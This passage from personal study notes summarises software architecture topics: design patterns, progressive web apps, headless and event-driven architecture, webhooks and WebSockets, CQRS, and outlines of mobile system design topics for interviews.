        Cross-functional teams - Helps team to take ownership of a feature end to end.

    When not to use -
        Small application
        Small team or project.

-----------------------------------------------------------------------------

---------------------

Seven popular design pattern

This video provides a summary of seven software design patterns, categorized into 
three types: creational, structural, and behavioral. 
These patterns offer reusable solutions to common programming problems.

Creational Patterns
    Creational patterns are focused on object creation.
    
    Singleton Pattern: Ensures that a class has only one instance and provides a single point 
    of access to it. An example is a logging system that uses a single logger for all activities.
    
    Builder Pattern: Used to construct complex objects step-by-step. This is useful when a 
    constructor would otherwise have many optional parameters, allowing for cleaner code and 
    method chaining.

    Factory Pattern: Creates objects without specifying the exact class that will be created. 
    It centralizes object creation logic into a single factory, which makes the code more 
    flexible and maintainable.

Structural Patterns
    Structural patterns deal with how objects relate to each other.

    Facade Pattern: Provides a simplified interface to a complex system of classes. It hides 
    the underlying complexity behind a single, clean interface, like a "buy now" button that 
    initiates multiple complex processes.

    Adapter Pattern: Allows objects with incompatible interfaces to work together. It acts 
    as a translator, similar to a physical adapter that lets a laptop plug into a different 
    type of port.

Behavioral Patterns
    Behavioral patterns handle communication and interaction between objects.

    Strategy Pattern: Allows an algorithm's behavior to be selected at runtime. It defines
     a family of interchangeable algorithms, such as different strategies for getting to 
     work (driving, biking, or taking the bus).

    Observer Pattern: Defines a one-to-many dependency between objects. When one object 
    (the subject) changes state, all of its dependents (the observers) are automatically 
    notified and updated. A YouTube subscription system is a good example of this pattern.





---

<a id="document-008"></a>
## Source: `consolidated_txt\Description-UI Design-Implementation.txt`

> Source content follows verbatim. The archived source is the canonical copy.

Progressive Web Apps (PWAs)

This video provides an in-depth summary of Progressive Web Apps (PWAs), which combine the best 
features of both web and mobile applications. The video explains their core features, how they work, 
their advantages, how to build them, and real-world examples.

What are PWAs?
    PWAs are a type of web application that offers an app-like experience directly through a browser. 
    They are built using standard web technologies like HTML, CSS, and JavaScript. Popular examples 
    of PWAs include Spotify, Telegram, and Pinterest.

Core Features
    1. Service Workers: These background scripts enable offline functionality by caching resources.
    2. HTTPS: Ensures a secure connection with encrypted data.
    3. Push Notifications: Re-engage users with updates and reminders.
    4. Web App Manifest: A JSON file that defines how the PWA behaves when installed on a device, 
    including its name and icon.
    5. Application Shell Architecture: Separates the app's user interface from its dynamic content 
    to provide faster loading times.

How They Work
    When a user interacts with a PWA, a service worker intercepts the request. It then decides 
    whether to fetch data from the server (if online) or from its offline cache (if offline). 
    This process ensures a smooth user experience regardless of the user's internet connectivity.

Advantages of PWAs
    PWAs are fast, reliable, and provide a native app-like feel without requiring a download from
    an app store. They reduce development costs by working across all devices and are highly 
    adaptive to different screen sizes. Additionally, they use less data and offer seamless offline 
    access.

Steps to create a PWA
    1. Plan a PWA with functionality
    2. Build front-end
    3. Implement service worker
    4. Set Up HTTPS
    5. Add a web app Manifest ( a json file containing app meta data)
    6. Testing of Web App.
    7. Optimize the Web App.
    8. Deployment
    9. Register for push notification (optional).
    10.Promote and monitor the PWA.


Real-World Examples
    Companies that have successfully implemented PWAs include OLX, Spotify, MakeMyTrip, Starbucks, 
    Twitter, Flipkart, Pinterest, Forbes, Alibaba.com, and Uber. The video highlights two specific 
    case studies:

    Twitter Lite: After implementing a PWA, it saw a 70% reduction in data usage, a 65% increase in pages 
        viewed per session, and improved load times.

    Uber: Their PWA was made accessible on 2G networks, reducing load times to under 3 seconds and helping 
        them gain millions of users in developing countries.

    PWA helps a lot when the services are offline or no internet connections. Ex - Twitter was loading 
    slowly, especially on 2G connections. After PWA it was loading faster even on slow networks with 
    70% less data usage. 

    PWA are more secured then Native App.
    Build from one code base for all platforms.

---------------------------------------------------------------------------------------------------------
========================================================================================================= 

HEADLESS ARCHITECHTURE

Headless architecture is a software design approach where the frontend (the user interface) is completely separated from the backend 
(where data storage, business logic, and content management occur). The connection between these layers is handled 
via APIs, allowing each to operate and evolve independently.

In practice, a **headless system** consists of:
- A backend (such as a headless CMS or other services) that manages and stores data/content, providing access only through APIs.
- A frontend that consumes this data and presents it to users, using any technology or framework desired (such as React, Vue, or mobile apps).

**Key benefits of headless architecture:**
- **Flexibility:** Developers can use any frontend technology and update user interfaces without backend changes.
- **Scalability:** Independent layers can be updated, scaled, and maintained separately, improving agility and reliability.
- **Omnichannel delivery:** The same backend can serve content to multiple frontends (e.g., website, mobile app, IoT devices), reducing duplication
 and centralizing content management.
- **API-centric integration:** Easy to integrate with third-party tools and services for payments, search, analytics, etc., via APIs.

**In summary:** Headless architecture decouples the "head" (UI) from the "body" (backend logic/content), enabling modular development, 
rapid deployment, and more customizable digital experiences.


This video explains the differences between headless and decoupled architectures, their respective advantages and disadvantages, and introduces 
Webnexs as a platform that supports both.

Headless Architecture
In a headless architecture, the front end is completely separate from the back end. The back end, which could be a CMS or an e-commerce platform, 
only provides data and functionality through an API.

Advantages:
    Flexibility: You can deliver content to various channels, such as websites, mobile apps, or smartwatches, from a single back-end source.
    Performance and Scalability: The front and back ends can be independently optimized and scaled to handle traffic and performance demands.
    User Experience: This architecture allows for a more personalized and tailored user experience.

Disadvantages:
    Complexity: The separation of components can increase complexity.
    Specialized Skills: It often requires developers with specialized skills to manage both the front and back ends.
    Development Effort: Building a headless system may require more development effort for initial setup and integrations.

Decoupled Architecture
A decoupled architecture is a variation of headless where the front end still has some access to specific back-end features, 
such as authentication, but maintains its independence. This offers more control and customization than a fully headless setup.

Advantages:
    Technological Freedom: You have the flexibility to use different technologies for the front and back ends.
    Easier Maintenance: Changes to one layer don't necessarily affect the other, making maintenance and updates easier.
    Security and Scalability: It offers enhanced security by isolating sensitive data and allows for independent scaling.

Disadvantages:
    Complexity: Like headless, this architecture can be complex to manage.
    Performance: There can be some performance overhead due to the communication between layers.
    Cost: It might have higher development and maintenance costs compared to a traditional monolithic architecture.

---------------------------------------------------------------------------------------------------------
========================================================================================================= 

Data pipeline

Collect - Data from different sources - Data Source, Data Stream, Application
                            |
                            *
Injest - Data load - Data loading in event queue
                            |
                            *
Store - Data store in Data Lake, Date Warehouse, Data Lakehouse
                            |
                            *
Compute - Data processing using batch processing and stream processing
                            |
                            *
Output computation - Compute for BI tools, dashboards, Data Science, Stream Analytics 

---------------------------------------------------------------------------------------------------------
========================================================================================================= 

WEBHOOK 

A webhook is a mechanism that allows one application to automatically send real-time data or event notifications to another 
application via HTTP when a specific event occurs. Unlike traditional APIs, where the client has to repeatedly 
check (poll) for new information, webhooks enable the server to "push" updates instantly to a predefined URL in the receiving system.

Essential details:
- **Webhooks rely on event-driven communication**—when an event (like a new order or updated record) happens in the source application, 
it triggers a POST request to the webhook URL provided by the receiving system.
- The payload of this request typically contains information about the event, formatted as JSON or XML.
- **This mechanism eliminates the need for polling**, reducing server load and enabling faster, more efficient integrations between systems.
- Webhooks are widely used for integrating web services, automating workflows, and building real-time applications, such as notifications,
payment processing, or synchronization between tools.

In summary: Webhooks provide a simple, effective way for different systems to communicate automatically when relevant events occur, 
using HTTP to instantly deliver information from one app to another[1][4][5].

---------------------------------------------------------------------------------------------------------
========================================================================================================= 

WEB SOCKET

A web socket is a network protocol that enables **real-time, full-duplex (two-way) communication** between a client (such as a web browser) 
and a server over a single, long-lived TCP connection. Unlike HTTP, which is request-response and closes the connection after each exchange, 
web sockets establish a persistent connection where both client and server can continuously send and receive data at any time.

Key points:
- The connection starts with an HTTP handshake, then upgrades to the WebSocket protocol if both sides agree.
- Data can flow instantly in either direction, which is essential for applications like **live chat, collaborative tools, 
online gaming, financial dashboards, or IoT device updates**.
- By eliminating the need for frequent reconnections or polling, web sockets greatly reduce **latency** and **bandwidth**, 
making them more efficient for real-time use cases.
- Web sockets are supported by all modern browsers and can transmit both text and binary data.

In summary: Web sockets are ideal for scenarios where **instant, interactive, and constantly updated communication** between 
client and server is required—enabling rich, real-time web and mobile applications.

---------------------------------------------------------------------------------------------------------
========================================================================================================= 

WEBHOOKS VS WEB SOCKETS

Webhooks and Web Sockets both enable real-time communication between applications, but they operate using 
fundamentally different models and are suited for different use cases.

- **Webhooks** are best for *one-way, event-driven notifications* where a server (sender) sends an HTTP POST 
to a predefined URL only when a specific event occurs. They are simple, easy to set up, and work 
well for integrating different services or automating workflows where real-time, ongoing interaction isn't needed.
- **Web Sockets** establish a *persistent, two-way communication channel* between a client and server, allowing 
both to send and receive data continuously in real time over a single connection. This makes them 
ideal for interactive, low-latency applications like live chat, gaming, or collaborative tools.

|         | Webhook                         | Web Socket                  |
|---------|---------------------------------|-----------------------------|
| Type    | One-way (server to client)      | Two-way (client ↔ server)   |
| Protocol| HTTP                            | ws:// or wss:// (WebSocket) |
| Lifespan| Event-triggered, short-lived    | Persistent, open connection |
| Use Case| Notifications, integrations     | Live chat, dashboards       |
| Scalability | Easier, stateless           | Harder, many open connections|
| Latency | Slight delay per event          | Instant, ultra-low latency  |

- **When to use webhooks:**
  - Infrequent or event-driven updates, server-to-server communication, automating tasks between disparate software platforms.
- **When to use web sockets:**
  - Continuous, interactive, and low-latency exchanges (e.g., live collaboration, streaming, chat, or online games).

In summary, use **webhooks** for simple, one-off event notifications, and **web sockets** for persistent, interactive communication needing real-time update flow.

---------------------------------------------------------------------------------------------------------
========================================================================================================= 

EVENT DRIVEN ARCHITECHTURE

Overview and Concept: EDA is about designing systems where components communicate via events asynchronously, 
without tight coupling. It embodies the publish-subscribe pattern where event producers (publishers) send 
events to an event broker (message broker or event bus), which then routes these events to various subscribers
(consumers) that independently react to them.

	•	Use Cases: Ideal for real-time notifications (like social media likes), live chat, logging segregation,
     caching, multiplayer games, and other scenarios needing asynchronous, scalable communication among 
     microservices or system components.

	•	High Decoupling: Publishers do not know subscribers, promoting independent deployment, scaling, and maintenance.
     Event-driven systems allow faster processing and reduce direct dependencies between services.

	•	Event Notification Pattern: Services publish specific events (e.g., payment success), which multiple independent
     subscribers can consume simultaneously to update inventory, send confirmation emails, or trigger UI changes without 
     blocking the main workflow.

	•	Reliability and Failure Handling: Events are handled by message brokers like RabbitMQ. If processing fails,
     events may remain in queues, be retried, or moved to dead letter queues for manual inspection, ensuring fault tolerance.

	•	Event-Carried State Transfer: Events can carry not just the occurrence but also the state changes between old
     and new state, enabling consumers to have full context for reactive processing.

	•	Event Sourcing: Instead of overwriting data, EDA can capture all changes as a sequence of immutable events stored 
    in an event store or log (e.g., Kafka). This supports auditing, temporal queries, and rollback, though it adds complexity.

	•	CQRS (Command Query Responsibility Segregation): To maintain performance and scale, read and write databases are 
    separated. Writes are event-sourced, and separate read databases (possibly materialized views) are updated asynchronously 
    to provide efficient querying.

	•	Pros and Cons: Benefits include high scalability, responsiveness, and flexibility. Challenges consist of increased 
    complexity, eventual consistency issues, debugging difficulty in distributed systems, and storage overhead for event logs.

	•	Technologies and Patterns: Discusses common tools like RabbitMQ for messaging and Kafka for streaming/event sourcing. 
    Code samples illustrate basic producer-consumer setups with queues.

---------------------------------------------------------------------------------------------------------
========================================================================================================= 

This video provides a beginner's guide to event-driven architecture, explaining its core concepts, use cases, 
design patterns, and associated technologies.

Core Concepts and Benefits
    Event-driven architecture is based on the publish-subscribe pattern. A publisher service sends an event to an 
    event broker, and one or more subscriber services consume these events without the publisher needing to know who 
    they are. This approach offers several benefits, including high decoupling between services, increased speed because 
    services don't have to wait for a response, and increased reliability because events are stored in a queue until 
    they are processed.

The video highlights use cases like:

    Real-time notifications for apps such as Facebook or Instagram.
    Live chat applications.
    Logging to segregate different types of logs.
    Caching and multiplayer games.

Design Patterns
    The video delves into four key design patterns for this architecture:

    * Event Notification: In this common pattern, a service publishes a notification event to a broker after a 
    critical action occurs (e.g., a payment is processed). Other services can then subscribe to this event and 
    perform their tasks simultaneously, such as updating inventory or sending a confirmation email.

    * Event Carried State Transfer: This pattern is similar to event notification, but the event message itself 
    includes the full state change, providing all the necessary information to subscribers without them needing 
    to query the original service.  

    * Event Sourcing: Instead of overwriting data, this pattern saves every change or event as a new record in an
     event store. This creates a complete, reliable audit log of all changes, making it possible to reconstruct 
     the state of the application at any point in time.

    * Command Query Responsibility Segregation (CQRS): This pattern separates the read and write operations of an 
    application, using an event store for all write commands and a separate read database for queries. This allows
    the databases to be scaled independently, but it introduces the challenge of eventual consistency, where the 
    read database might not be immediately in sync with the write database.

Features - 

    * Decouples the services.
    * Scalability.
    * Realtime processing

EDA fits well with microservice architechture.

---------------------------------------------------------------------------------------------------------
========================================================================================================= 

CQRS - Command query Responsibility Segregation
It is concerned with DB. The DB will have two domains -
    1. For Command - This will be responsible for write operations.
    2. For Query   - This will be responsible for read operations.
NOTE - When new data comes for UPSERT to command part, that data will be pushed to a queue. This data will be updated to the Query part 
asynchronously.
This seperation helps to optimize read and write operations independently improving scalability.


---------------------------------------------------------------------------------------------------------
========================================================================================================= 

EVENT BROKERS

In event-driven architecture (EDA), an event broker acts as a central mediator that facilitates communication between 
event producers and consumers. It's a crucial component for enabling loose coupling and real-time interactions between 
different parts of a system. Essentially, it's the middleware that receives, routes, and delivers events, allowing 
applications to react to changes in the system without needing to know about each other directly. 

Here's a more detailed explanation:

    Event Producers:
        These are the applications or services that generate and publish events. For example, a payment service might 
        publish an "order processed" event. 

    Event Brokers:
        These act as intermediaries, receiving events from producers and forwarding them to the appropriate consumers. 
        They can be hardware appliances, software, or SaaS offerings. 

    Event Consumers:
        These are the applications or services that subscribe to specific events and react to them. For instance, a 
        shipping service might subscribe to the "order processed" event and initiate the shipping process. 

    Loose Coupling:
        By using an event broker, producers and consumers are decoupled, meaning they don't need to know about each 
        other's existence or implementation details. This makes the system more flexible and easier to maintain. 

Key functionalities of an event broker:
    Routing:
        The event broker uses message exchange patterns (like publish-subscribe) to route events to the correct subscribers. 
    Buffering/Persistence:
        It can temporarily store events if consumers are unavailable, ensuring events are not lost. 
    Filtering:
        Some event brokers allow filtering events based on specific criteria, ensuring that consumers only receive relevant events. 
    Scalability:
        Event brokers are designed to handle large volumes of events and can be scaled to meet the demands of the system. 

Examples of event brokers:
    Apache Kafka
    RabbitMQ
    Amazon SNS/SQS
    Google Pub/Sub
    Solace PubSub+
    SAP Event Mesh 
In essence, the event broker is the backbone of an EDA, enabling efficient and reliable communication 
between different parts of a distributed system. 

---------------------------------------------------------------------------------------------------------
========================================================================================================= 

Common architechture implementations - 
1. N-Tier architechture - Here we have some layers which communicate via each other -> 
Client -> Presentation Layer -> Business Layer -> Data Access Layer -> Database.

2. Monolithic architechture - Here all the N-Tiers (of n-tier architechture) is bundled into a single bundle.

3. Microservice architechture - Here 
Client (Sends request)-> API Gateway -> Servies to different domain of application. 
Services communicate to its DB and other internal libraries.

4. Event driven architechture - 
Consumers connected to Producers. And react to the producer's output.

---------------------------------------------------------------------------------------------------------
========================================================================================================= 

Mobile application can be native or cross-platform 
Native apps like for android and ios. Cross-platform app developement has one downside we can only include 
features which are common.

---------------------------------------------------------------------------------------------------------
========================================================================================================= 

Netflix Architechture - 
    Users (From different screens) ->
    -> AWS Elastic Load Balancer
    -> API gateway (for checking authentication, authorization, rate limiting)
    -> APIs (redirected to set of APIs)
        -> Interacting with diff DB + Cache
        -> Async capability with a Stream processing pipeline 
        -> For searching it is using Kafka search
        -> For realtime data processing they have - Apache Spark Streaming Cluster.

---------------------------------------------------------------------------------------------------------
========================================================================================================= 

Best Practice for Mobile design
    - Clear pattern
    - Dependency injection
    - No logic in views
    - Modular Architechture
    - Composition over inheritance
    - Minimize State duplication
    - Use Async Await
    - Unidirectional data flow
    - Use DTOs

---------------------------------------------------------------------------------------------------------
========================================================================================================= 

The video titled "Top 5 Mobile System Design Concepts Explained" provides a detailed overview of 
five crucial concepts for mobile architecture and interviews. (Get Few Details)

1. API Communication Protocols
The video discusses four protocols for data exchange between a mobile app and its backend:
    a. REST: The most popular choice, offering simplicity and scalability, but can lead to over-fetching.
    b. WebSockets: Enables real-time, bidirectional communication, ideal for live chats.
    c. GraphQL: Allows clients to request only the data they need, preventing over-fetching.
    d. gRPC: A high-performance framework built on HTTP/2, offering low latency and strong typing.

2. Real-time Updates
This section explores methods for providing a responsive user experience:
    a. HTTP Polling: The client repeatedly asks for new data, which is simple but inefficient.
    b. HTTP Long Polling: The server holds a request open until new data is available, reducing latency.
    c. Server-Sent Events (SSE): A one-way channel for the server to stream data to the client, 
    more efficient than long polling.
    d. WebSockets: Provides true bidirectionality and low latency for interactive apps.
    e. Push Notifications: A battery-efficient way to send alerts even when the app is not running.

*3. Storage
The video covers various storage solutions for performance, security, and data retrieval:
    1. Key-Value Storage: Simple and fast for small, unstructured data like user settings.
    2. Database: Structured solutions like SQLite for complex, relational data.
    3. File Storage: Used for large, unstructured data like images and videos.
    4. Secure Storage: OS-level solutions like Keychain on iOS or KeyStore on Android for sensitive data.

4. Pagination
Pagination is discussed as a technique to handle large datasets efficiently. The video explains four strategies:
    1. Limit-Offset: Simple but can be inefficient with large datasets.
    2. Page-Based: Similar to limit-offset, using page numbers.
    3. Key-Set: Faster and more stable for large datasets by using a unique identifier.
    4. Cursor-Based: A highly efficient and scalable method for large, dynamic datasets.

5. Dependency Injection
The final concept is a design pattern that provides a class with its dependencies. This improves:
    1. Loose Coupling: Components are not tightly bound, making them easier to manage.
    2. Testability: Dependencies can be easily swapped for unit testing.
    3. Maintenance and Flexibility: Code is more maintainable and flexible by centralizing dependency management.

---------------------------------------------------------------------------------------------------------
========================================================================================================= 

SOLID Principle (From UI stand point)


This video provides a summary of the SOLID principles of object-oriented design, using examples from iOS development to illustrate each one.

1. Single Responsibility Principle (SRP)
The SRP states that a class should have only one reason to change. A violation of this principle is often seen in 
the "massive view controller" problem in iOS, where a UIViewController handles UI, networking, and database logic, giving 
it too many reasons to change. The solution is to break down these responsibilities into smaller, more focused classes 
to improve maintainability and reduce complexity.

2. Open/Closed Principle (OCP)
The OCP dictates that software entities should be open for extension but closed for modification. A violation would be a 
news feed application that uses a long if/else statement in a cellForRow method to handle different cell types. This 
becomes problematic because adding a new cell type requires modifying the existing code. A better approach is to use 
protocols like CellViewModel and ConfigurableTableViewCell to allow new cell types to be added without changing the 
core cellForRow logic.

3. Liskov Substitution Principle (LSP)
The LSP states that subtypes must be substitutable for their base types without changing the correctness of the program. 
An example of a violation is a UIVisualEffectView that inherits from UIView but breaks the UI if its transparency is changed, 
as it doesn't uphold the contract of its base class.

4. Interface Segregation Principle (ISP)
The ISP states that clients should not be forced to depend on interfaces they do not use. A violation would be a single, 
large ChatProtocol with many methods that is implemented by different chat entities (e.g., group chat, secret chat) that 
only use a subset of the methods. The solution is to split the large protocol into smaller, more specific protocols so each 
entity only has to implement the functionality it needs.

5. Dependency Inversion Principle (DIP)
The DIP states that high-level modules should not depend on low-level modules; both should depend on abstractions. A 
violation of this principle is a UIViewController that directly accesses a specific database like CoreData. If the database
 is changed to something else, the view controller's code needs to be rewritten. The solution is to introduce an abstraction,
  like a FeedProvider interface, that both the UIViewController and the specific database implementation depend on, thereby 
  decoupling them.



---

<a id="document-009"></a>
## Source: `consolidated_txt\Description-UI Framework - AAAAA.txt`

> Source content follows verbatim. The archived source is the canonical copy.

---------------------------------------------------------------------------------------------------------
========================================================================================================= 

Mobile System Design

• Mobile Domain
    
    • UI Frameworks
        • Declarative
            • iOS: SwiftUI
            • Android: Jetpack Compose
        • Imperative
            • iOS: UIKit
            • Android: View System (XML / Code)
    
    • Lifecycle Management
        • iOS: UIViewController, AppDelegate, SceneDelegate
        • iOS: SwiftUI View
        • Android: Activity, Fragment, Application
        • Android: Jetpack Compose

    • Threading & Concurrency
        • iOS: GCD, Operation Queue, async/await, Tasks, Actors
        • Android: Looper, Handler, ThreadPoolExecutor, Coroutines

    • Navigation
        • iOS: UINavigationController, SwiftUI NavigationStack
        • Android: Navigation Component
        • Coordinator pattern
        • Deep Links

    • Data Binding
        • iOS: Completion handlers, Combine, KVO, ObservableObject
        • Android: LiveData, Kotlin Coroutines (Flow/StateFlow)

    • Runtime
        • Android VM & Runtime
        • iOS Runtime


---------------------------------------------------------------------------------------------------------
========================================================================================================= 

• API Design & Networking

    • Communication Protocols
        • REST
        • Websockets
        • GraphQL
        • gRPC
    
    • Real-time Updates
        • HTTP Polling
        • HTTP Long-Polling
        • Server-Sent Events (SSE)
        • WebSockets
        • Push Notifications

    • Pagination
        • Limit-Offset Pagination
        • Page-Based Pagination
        • Keyset Pagination
        • Cursor-Based Pagination

    • API Integration
        • HTTP Clients
            • iOS: URLSession, Alamofire
            • Android: OkHttp, Retrofit
        • Serialization & Parsing
            • iOS: Codable / Decodable
            • iOS: JSONDecoder / JSONEncoder customization
            • Android: Moshi / Gson
            • Android: kotlinx.serialization
            • DTO & Domain model mappers
        • Background Calls
            • iOS: URLSession background session
            • Android: WorkManager, JobScheduler
        • Delta Updates
            • Using Timestamps
            • Using SequenceID
            • Using ETAG
        • Offline & Sync
            • Conflict resolution
            • Queueing
            • Background retry
        • Batched Requests
        • Resumable Uploads / Downloads
        • Prefetching


    • Caching Strategies
        • HTTP Cache-Control Headers
        • ETag / Last-Modified
        • Memory Cache
            • iOS: NSCache
            • Android: LRUCache
        • Disk Cache
        • Custom Cache Invalidation Strategies

    • Authentication
        • Basic Login/Password over https
        • Third-Party Logins
            • Sign in with Apple / Google
            • OAuth 2.0
            • OpenID
        • Biometric Authentication
        • Multi-Factor Authentication
        • Access Token & Refresh Token Flow
        • Token storage best practices

    • Retry Policies
        • Exponential Backoff
        • Linear Backoff
        • Circuit Breakers
        • Retrying after OAuth token refresh

    • API Evolution & Backward compatibility
        • URI Versioning
        • Adding / removing fields

    • CDN

---------------------------------------------------------------------------------------------------------
========================================================================================================= 

• Software Architecture & Design Patterns

    • App-Wide Architectural patterns
        • MVC
        • MVP
        • MVVM
        • MVI
        • Clean Architecture
        • VIPER
        • Redux

    • Design Patterns (GO4)
        • Creational
            • Singleton
            • Factory Method
            • Builder
            • Abstract Factory
            • Prototype
        • Structural
            • Facade
            • Proxy
            • Adapter
            • Decorator
            • Composite
            • Bridge
            • Flyweight
        • Behavioral
            • Observer
            • Chain of responsibility
            • Strategy
            • Mediator
            • Command
            • Memento
            • Interpreter
            • Visitor
    • Other
        • Dependency Injection
            • iOS: Manual DI in Swift
            • Android: Manual DI in Kotlin
            • iOS: Swinject
            • Android: Hilt, Dagger
        • Delegate
        • Reactive Programming
        • Service Locator
        • Feature flags & Remote Config

---------------------------------------------------------------------------------------------------------
========================================================================================================= 

• Data Storage

    • Key-Value Storage
        • iOS: UserDefaults
        • Android: SharedPreferences, Preferences  DataStore

    • Database
        • SQLite
        • Realm
        • iOS: Core Data
        • Android: Room
        • ObjectBox

    • Secure Storage
        • iOS: Keychain
        • Android:EncryptedSharedPreferences, Jetpack Security

    • File Storage

    • Binary Storage
        • Android: Proto DataStore

    • Performance & Optimization
        • Memory Management
            • Common Leak Sources
            • Leak Detection
            • Profiling & Metrics
        • CPU & Battery
            • Background Task Scheduling
            • Power-Saving modes
                • iOS: App Nap
                • Android: Doze Mode
        • Rendering & Animation
        • App Startup Time
        • Optimize Geo-Location Usage
        • App Size

---------------------------------------------------------------------------------------------------------
========================================================================================================= 

• Observability & Testing

    • Unit Testing
    • iOS: XCTest
    • Android: JUnit

    • Mocking Frameworks
    • iOS: Mockingbird
    • Android: Mockito

    • Integration Testing

    • UI Testing
    • iOS: XCUITest, EarlGrey 2.0
    • Android: Espresso, UI Automator

    • CI / CD

    • E2E Testing
        • Detox, Appium
    
    • Beta Distribution & Rollouts
    • Logging & Monitoring
    • Metrics & Dashboards
    • Crash Reporting

---------------------------------------------------------------------------------------------------------
========================================================================================================= 

• Privacy & Security
    • Data Encryption
    • Secure Storage
    • Minimize Data Collection
    • Minimize Permission Usage
    • Data Retention & Deletion
    • Code security, integrity, obfuscation
    • Privacy Compliance

---------------------------------------------------------------------------------------------------------
========================================================================================================= 

• Advanced Topics
    • On-Device Machine Learning
    • Augmented & Virtual Reality
    • Wearables
    • Foldables & Multi-Window UIs
    • Server-Driven UI
    • Cross-Platform Mobile Development
    • Internationalization

---------------------------------------------------------------------------------------------------------
========================================================================================================= 

• Interview Strategy (Non Tech)

    • Lead the conversation
    
    • Clarify requirements
        • Ask questions to reduce ambiguity
        • Determine scope: client, API, backend
        • Define functional requirements
        • Define non-functional requirements
            • Offline mode
            • Minimize traffic bandwidth
            • Minimize battery consumption
            • Optimize scroll: FPS = 60
            • Data consistency: strong vs eventual
            • Address scale of the engineering team
        • Define out of scope
        • Address scale
            • DAU: Daily active users
        • Address authentication
        • Address target OS versions
    
    • Problem Navigation
        • Structural approach: Requirements, Data Model & API, High Level Design, Deep Dives
        • Prioritize: solve most important problems
        • BFS than DFS
        • Foresee common problems
        • Learn the basics of the C4 Model
    
    • Communicate Effectively
        • Organize information in a logical way
        • Bring relevant context
        • Make complex topics easily digestible
    
    • Articulate trade-offs
        • Communicate benefits of your design choice
        • Bring up multiple solutions and assess their pros and cons
        • Articulate conflicting approaches with pros/cons
    
    • Engage with interviewer
        • Listen carefully
        • React to feedback and questions
        • Deep dive if requested
        • Be ready to accept your mistakes and fix the

    -------------------
---------------------------------------------------------------------------------------------------------------


---

<a id="document-010"></a>
## Source: `consolidated_txt\Description-UI Framework-Topics.txt`

> Source content follows verbatim. The archived source is the canonical copy.

---------------------------------------------------------------------------------------------------------
========================================================================================================= 
Advanced Topics
Here are details for a few advanced topics in mobile system design.

---------------------------------------------------------------------------------------------------------

a. On-Device Machine Learning
    On-device machine learning (ML) runs ML models directly on the user's device rather than on a server. 
    This offers several benefits:
    - Privacy: User data doesn't need to be sent to a server.
    - Speed: Processing happens instantly without network latency.
    - Offline Functionality: ML features work even without an internet connection.
    - Frameworks: Developers use frameworks like Core ML for iOS and TensorFlow Lite for Android to integrate 
    pre-trained models into their apps.

b. Augmented & Virtual Reality
    Augmented Reality (AR) overlays digital information onto the real world, while Virtual Reality (VR) 
    creates a fully immersive, 
    computer-generated environment.
    - iOS: ARKit is Apple's framework for creating AR experiences.
    - Android: ARCore is Google's platform for building AR apps.
    - Headsets: Both AR and VR are often experienced through dedicated headsets, but mobile phones can also 
    serve as the display for simpler experiences.

c. Wearables
    Wearables are smart electronic devices worn on the body, such as smartwatches and fitness trackers. 
    Mobile apps need to be designed to communicate with these devices, often via Bluetooth.
    - iOS: The WatchKit framework is used to build apps for the Apple Watch.
    - Android: Wear OS is Google's operating system for smartwatches.

d. Foldables & Multi-Window UIs
    Modern smartphones with foldable screens and multi-window UIs present new challenges and opportunities 
    for developers.
    - Responsive Design: Apps must be able to adapt their layout to different screen sizes and aspect ratios, 
    whether the device is folded or unfolded.
    - Seamless Transitions: The app's state should be preserved when the device is folded or a window is resized.
    - Drag-and-Drop: Multi-window UIs enable new interactions like dragging and dropping content between two 
    different apps.

e. Server-Driven UI
    Server-driven UI (SDUI) allows the server to dictate the layout and components of a mobile app's screen.
    - Flexibility: Developers can change the UI without requiring an app update, providing greater agility.
    - Dynamic Content: The app can display different UIs based on user profile, A/B testing, or other 
    -side logic.
    - Implementation: The client app fetches a JSON or XML payload from the server that describes the UI, 
    and then renders it using a set of pre-defined components.

f. Cross-Platform Mobile Development
    Cross-platform mobile development involves building apps that can run on multiple operating systems (like 
    iOS and Android) from a single codebase.
    - Frameworks: Popular cross-platform frameworks include React Native, Flutter, and Xamarin.
    - Trade-offs: While this approach can save time and money, it may come with performance limitations or a 
    less "native" user experience compared to native development.

g. Internationalization
    Internationalization (i18n) is the process of designing an app so that it can be adapted to various languages 
    and regions without requiring changes to the code.
    - Localization: This is the process of adapting the app for a specific locale, which includes translating text, 
    adjusting for cultural norms, and handling different date and currency formats.
    - Support: Both iOS and Android provide robust support for internationalization and localization, with tools 
    for managing string files and adapting layouts for right-to-left languages.

---------------------------------------------------------------------------------------------------------
========================================================================================================= 

� API Design & Networking
Here is a breakdown of the key concepts in API design and networking for mobile systems.

---------------------------------------------------------------------------------------------------------

* Communication Protocols
    - REST (Representational State Transfer): A standard architectural style for building 
    web services. It uses standard HTTP methods (GET, POST, PUT, DELETE) to perform CRUD 
    (Create, Read, Update, Delete) operations on resources.
    - Websockets: A communication protocol that provides full-duplex communication channels 
    over a single TCP connection. This allows for real-time, bi-directional data exchange 
    between a client and a server.
    - GraphQL: An API query language that gives clients the power to ask for exactly the data
    they need, and nothing more. This reduces over-fetching and under-fetching of data.
    - gRPC: A high-performance, open-source RPC (Remote Procedure Call) framework that uses 
    Protocol Buffers for efficient data serialization. It's often used for microservices 
    and other high-performance communication.

---------------------------------------------------------------------------------------------------------

* Real-time Updates
    - HTTP Polling: The client repeatedly makes requests to the server at regular intervals to 
    check for new data. This is inefficient as it creates unnecessary traffic.
    - HTTP Long-Polling: The client makes a request to the server, and the server holds the 
    connection open until new data is available or a timeout occurs.
    - Server-Sent Events (SSE): A server-push technology that allows a server to send automatic 
    updates to a client over a single HTTP connection. It's a one-way communication channel from server to client.
    - WebSockets: As mentioned above, it provides a persistent, full-duplex connection for real-time data exchange.
    - Push Notifications: A mechanism for sending messages from an app publisher to an app user. Notifications
     are typically delivered through the device's operating system and don't require the app to be open.

---------------------------------------------------------------------------------------------------------

* Pagination
    Pagination is a technique for splitting large datasets into smaller, manageable chunks.
    - Limit-Offset Pagination: A common method where you request a specific number of items (limit) 
    starting from a certain position (offset). This can be inefficient for large datasets.
    - Page-Based Pagination: The server returns data in numbered pages. The client requests a specific 
    page number. This can also be inefficient if pages are added or removed, leading to incorrect results.
    - Keyset Pagination / Cursor-Based Pagination: A more robust method where the client requests a set 
    of data "after" a specific key or cursor. This is more efficient for large datasets as it avoids the 
    performance issues of limit-offset pagination.

---------------------------------------------------------------------------------------------------------
* API Integration
    
    HTTP Clients:
        - iOS: 
            "URLSession" is Apple's native API for handling network requests. 
            "Alamofire" is a popular third-party library that provides a more convenient, high-level API.
        - Android: 
            "OkHttp" is a powerful, efficient HTTP client. 
